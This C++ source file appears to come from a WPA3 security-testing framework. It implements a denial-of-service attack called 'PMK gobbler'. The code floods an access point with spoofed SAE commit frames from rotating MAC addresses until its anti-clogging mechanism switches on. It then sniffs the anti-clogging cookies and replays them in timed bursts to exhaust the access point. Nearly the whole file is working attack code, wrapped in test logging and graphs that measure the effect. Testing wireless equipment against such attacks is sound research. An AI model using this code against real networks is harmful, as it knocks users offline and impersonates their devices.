#include "attacks/DoS_hard/PMK_gobbler/pmk_gobbler.h"
#include <chrono>
#include <memory>
#include <thread>
#include <utility>
#include "attacks/DoS_hard/cookie_guzzler/capture_commit_values.h"
#include "attacks/DoS_hard/dos_results.h"
#include "attacks/DoS_soft/bl0ck/bl0ck.h"
#include "attacks/components/sniffer_helper.h"
#include "ex_program/external_actors/ExternalConn.h"
#include "interrupt.h"
#include "logger/log.h"
#include "net_parser/radiotap_defs.h"
#include "observer/resource_checker.h"
#include "observer/station_counter.h"
#include "system/firmware/ath9k_htc.h"
#include "system/hw_capabilities.h"
using namespace std;
using namespace chrono;

namespace wpa3_tester::pmk_gobbler {
namespace {
constexpr int PCAP_SNAPSHOT_LEN = 2000;
constexpr int PCAP_READ_TIMEOUT_MS = 100;
constexpr int PCAP_PROMISC = 1;

class PcapCapture {
	using PcapPtr = std::unique_ptr<pcap_t, void (*)(pcap_t *)>;
	PcapPtr handle_{ nullptr, [](pcap_t *h) {
						if(h) { pcap_close(h); }
					} };
public:
	PcapCapture(const string &iface, const string &filter) {
		char errbuf[PCAP_ERRBUF_SIZE];
		pcap_t *raw = pcap_open_live(iface.c_str(), PCAP_SNAPSHOT_LEN, PCAP_PROMISC, PCAP_READ_TIMEOUT_MS, errbuf);
		if(!raw) { throw run_err("pcap_open_live failed: {}", string(errbuf)); }
		handle_.reset(raw);
		bpf_program fp{};
		if(pcap_compile(handle_.get(), &fp, filter.c_str(), 1, PCAP_NETMASK_UNKNOWN) != 0) {
			throw run_err("BPF compile failed ({}): {}", filter, string(pcap_geterr(handle_.get())));
		}
		const int set_result = pcap_setfilter(handle_.get(), &fp);
		pcap_freecode(&fp);
		if(set_result != 0) { throw run_err("pcap_setfilter failed: {}", string(pcap_geterr(handle_.get()))); }
		if(pcap_setnonblock(handle_.get(), 1, errbuf) != 0) {
			throw run_err("pcap_setnonblock failed: {}", string(errbuf));
		}
	}

	[[nodiscard]] pcap_t *get() const { return handle_.get(); }
};
}

optional<ACMCookie> parse_acm_response(const frame_raw_t &frame) {
	const auto sae = sae_helper::parse_sae_commit(frame);
	if(!sae || sae->token.empty()) { return nullopt; }
	const uint16_t radiotap_len = radiotap::get_rt_len(frame);
	if(!radiotap_len || frame.size() < radiotap_len + offsetof(dot11::MgmtHdr, addr1) + MacAddr::len) {
		return nullopt;
	}
	return ACMCookie{ .sta_mac = MacAddr(frame.data() + radiotap_len + offsetof(dot11::MgmtHdr, addr1)),
		.token = sae->token };
}

void capture_cookies(const string &sniff_iface, const MacAddr &ap_mac, CookieStore &store) {
	const PcapCapture capture(sniff_iface, "wlan type mgt subtype auth and wlan addr2 " + ap_mac.to_string());
	components::poll_sniffer<monostate>(capture.get(), nullopt, [&](const frame_raw_t &frame) -> optional<monostate> {
		if(store.stop.load()) { return monostate{}; }
		if(auto entry = parse_acm_response(frame)) {
			scoped_lock lock(store.mtx);
			const auto [it, inserted] = store.queue.insert_or_assign(entry->sta_mac, *entry);
			if(inserted) {
				log(LogLevel::DEBUG, "Cookie captured for {}, queue size {}", entry->sta_mac, store.queue.size());
			}
		}
		return nullopt;
	});
	log(LogLevel::INFO, "Cookie capture stopped");
}

pair<ACMCookie, int> trigger_acm(const string &iface, const string &sniff_iface, const string &att_mac,
	const MacAddr &ap_mac, const int acm_pause_millisec, const int trigger_count, const sae_helper::SAEPair &sae_params,
	const int burst_size) {
	auto sock = bl0ck_attack::get_unblocking_socket(iface);
	const int fd = sock.fd;
	const sockaddr_ll &addr = sock.addr;
	const PcapCapture capture(sniff_iface, "wlan type mgt subtype auth");
	log(LogLevel::INFO, "Triggering ACM (max {} frames, burst {})...", trigger_count, burst_size);
	int ap_responses = 0;
	int any_frames = 0;
	for(int i = 0; i < trigger_count; i += burst_size) {
		const int this_burst = burst_size <= (trigger_count - i) ? burst_size : (trigger_count - i);
		for(int j = 0; j < this_burst; ++j) {
			const auto bytes = make_sae_commit(ap_mac, firmware::get_rotating_ath_masker_mac(att_mac), sae_params);
			sendto(
				fd, bytes.data(), bytes.size(), MSG_DONTWAIT, reinterpret_cast<const sockaddr *>(&addr), sizeof(addr));
		}
		auto result = components::poll_sniffer<ACMCookie>(
			capture.get(), milliseconds(acm_pause_millisec), [&](const frame_raw_t &res_frame) -> optional<ACMCookie> {
				if(const auto sae = sae_helper::parse_sae_commit(res_frame)) {
					const uint16_t rt_len = radiotap::get_rt_len(res_frame);
					if(rt_len && res_frame.size() >= rt_len + offsetof(dot11::MgmtHdr, addr2) + MacAddr::len) {
						const MacAddr from(res_frame.data() + rt_len + offsetof(dot11::MgmtHdr, addr2));
						if(++any_frames <= 3) {
							log(LogLevel::DEBUG,
								"trigger_acm: frame from={} status={} scalar={}",
								from,
								sae->status,
								sae->scalar.size());
						}
						if(from == ap_mac && ++ap_responses <= 5) {
							log(LogLevel::DEBUG,
								"trigger_acm: AP status={} scalar={} token={}",
								sae->status,
								sae->scalar.size(),
								sae->token.size());
						}
					}
				}
				if(auto cookie = parse_acm_response(res_frame)) {
					if(!cookie->token.empty()) { return cookie; }
				}
				return nullopt;
			});
		if(holds_alternative<ACMCookie>(result)) {
			log(LogLevel::INFO, "ACM confirmed active after {} frames", i + this_burst);
			return { get<ACMCookie>(result), i + this_burst };
		}
	}
	throw run_err("ACM not activated after {} frames", trigger_count);
}

void burst_with_cookies(const string &iface, const string &sta_mac, const MacAddr &ap_mac, CookieStore &store,
	const int attack_time_sec, const sae_helper::SAEPair &sae_params, const size_t burst_size,
	const size_t frames_per_second_limit, const int /*cookie_wait_ms*/) {
	const auto sock = bl0ck_attack::get_unblocking_socket(iface);
	const int fd = sock.fd;
	const sockaddr_ll &addr = sock.addr;
	log(LogLevel::INFO, "Burst phase started, duration: {}s", attack_time_sec);
	dos_helpers::timed_burst(
		fd, addr, attack_time_sec, burst_size, frames_per_second_limit, [&]() -> optional<frame_raw_t> {
			optional<ACMCookie> entry;
			{
				scoped_lock lock(store.mtx);
				if(!store.queue.empty()) {
					const auto it = store.queue.begin();
					entry = std::move(it->second);
					store.queue.erase(it);
				}
			}
			// always send a trigger to keep cookie supply
			const auto t_bytes = make_sae_commit(ap_mac, firmware::get_rotating_ath_masker_mac(sta_mac), sae_params);
			sendto(fd,
				t_bytes.data(),
				t_bytes.size(),
				MSG_DONTWAIT,
				reinterpret_cast<const sockaddr *>(&addr),
				sizeof(addr));
			if(!entry) {
				interruptible_sleep(milliseconds(100)); //TODo hardcoded
				return nullopt;
			}
			auto burst_params = sae_params;
			burst_params.token = entry->token;
			return optional{ make_sae_commit(ap_mac, entry->sta_mac, burst_params) };
		});
	store.stop.store(true); // signal capture thread to exit
}

void run_attack(RunStatus &rs) {
	const ActorPtr ap = rs.get_actor("ap");
	const ActorPtr att = rs.get_actor("attacker");
	const ActorPtr gc = rs.get_actor("get_commit");
	const auto &att_cfg = rs.config().at("attack_config");
	const int acm_pause_millisec = att_cfg.at("acm_pause_millisec");
	const int trigger_count = att_cfg.at("acm_trigger_count");
	const int attack_time = att_cfg.at("attack_time_sec");
	const size_t burst_size = att_cfg.at("burst_size").get<size_t>();
	const size_t frames_per_sec = att_cfg.at("frames_per_second_limit").get<size_t>();
	const int cookie_wait_ms = att_cfg.at("cookie_wait_ms");
	const optional<sae_helper::SAEPair> sae_params = cookie_guzzler::get_commit_values(
		rs, gc.get(SK::iface), att.get(SK::iface), ap.get(SK::ssid), ap.get(SK::mac), 30);
	if(!sae_params.has_value()) { throw run_err("SAE Commit capture failed"); }
	hw_capabilities::run_cmd({ "ip", "link", "set", gc.get(SK::iface), "down" });
	//  force AP into ACM mode
	rs.start_observers();
	interruptible_sleep(seconds(att_cfg.at("sleep_before_sec")));
	rs.process_manager.write_log_all(ATTACK_START_tag);
	trigger_acm(att.get(SK::iface),
		att.get(SK::iface),
		att.get(SK::mac),
		ap.get(SK::mac),
		acm_pause_millisec,
		trigger_count,
		sae_params.value(),
		1); //not use burst
	rs.process_manager.write_log_all("@AKM_trigger");
	CookieStore store;
	thread capture_thread([&] {
		try {
			capture_cookies(att.get(SK::iface), ap.get(SK::mac), store);
		} catch(const exception &e) {
			log(LogLevel::ERROR, "Capture thread: {}", e.what());
			store.stop.store(true);
		}
	});
	try {
		burst_with_cookies(att.get(SK::iface),
			att.get(SK::mac),
			ap.get(SK::mac),
			store,
			attack_time,
			sae_params.value(),
			burst_size,
			frames_per_sec,
			cookie_wait_ms);
	} catch(const exception &e) {
		log(LogLevel::ERROR, "burst_with_cookies failed: {}", e.what());
		store.stop.store(true);
		if(capture_thread.joinable()) { capture_thread.join(); }
		throw;
	}
	rs.process_manager.write_log_all(ATTACK_STOP_tag);
	if(capture_thread.joinable()) { capture_thread.join(); }
	interruptible_sleep(seconds(att_cfg.at("sleep_after_sec")));
	ap->disconnect();
}

void stats_attack(const RunStatus &rs) {
	vector<unique_ptr<GraphElements>> elements;
	rs.log_events(elements, { DISCONNECT, CONNECT, TESTER_TAGS });
	rs.log_events(elements, { { "client", "@AKM_trigger", "AKM trigger", "black" } });
	observer::station_counter::create_station_graph(rs, "ap", elements);
	observer::resource_checker::create_graph(rs, rs.get_actor("ap").get(SK::source), elements);
	dos_results::add_ack_fail_stats(rs);
	//TODO test observer::tshark::generate_time_series_retry_graph(rs, "attacker");
}
}
